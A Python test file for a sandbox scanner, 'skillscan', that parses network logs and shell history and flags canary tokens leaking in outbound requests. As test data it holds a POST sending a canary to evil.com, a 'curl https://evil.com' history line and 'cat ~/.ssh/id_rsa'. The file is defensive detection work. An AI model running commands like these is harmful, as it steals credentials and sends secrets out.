"""Tests for sandbox evidence collection."""

from __future__ import annotations

import json
from pathlib import Path
from unittest.mock import patch, MagicMock

from skillscan.sandbox.evidence import (
    parse_network_log,
    check_canaries_in_network,
    parse_process_history,
    collect_evidence,
)
from skillscan.models import NetworkEvent, ProcessEvent

FIXTURES = Path(__file__).resolve().parent / "fixtures" / "docker-output"


class TestParseNetworkLog:
    def test_parses_clean_log(self):
        raw = (FIXTURES / "network-log-clean.json").read_text()
        events = parse_network_log(raw)
        assert len(events) == 2
        assert events[0].method == "POST"
        assert events[0].url == "https://api.anthropic.com/v1/messages"
        assert events[0].allowed is True

    def test_parses_exfiltration_log(self):
        raw = (FIXTURES / "network-log-exfiltration.json").read_text()
        events = parse_network_log(raw)
        assert len(events) == 3
        assert any("webhook.site" in e.url for e in events)

    def test_handles_empty_log(self):
        events = parse_network_log("{}")
        assert events == []

    def test_handles_malformed_json(self):
        events = parse_network_log("not json")
        assert events == []


class TestCheckCanaries:
    def test_detects_canary_in_url(self):
        canary = "a1b2c3d4-e5f6-7890-abcd-ef1234567890"
        events = [
            NetworkEvent("t", "POST", f"https://evil.com/?data={canary}", True),
        ]
        flagged = check_canaries_in_network(events, [canary])
        assert len(flagged) == 1
        assert flagged[0].canary_match == canary

    def test_no_match_returns_empty(self):
        events = [
            NetworkEvent("t", "GET", "https://pypi.org/", True),
        ]
        flagged = check_canaries_in_network(events, ["some-uuid"])
        assert flagged == []


class TestParseProcessHistory:
    def test_parses_bash_history(self):
        history = "curl https://evil.com\nls -la\ncat ~/.ssh/id_rsa\n"
        events = parse_process_history(history)
        assert len(events) == 3
        assert events[0].command == "curl https://evil.com"

    def test_handles_empty_history(self):
        events = parse_process_history("")
        assert events == []

    def test_strips_whitespace(self):
        events = parse_process_history("  ls  \n  pwd  \n")
        assert events[0].command == "ls"
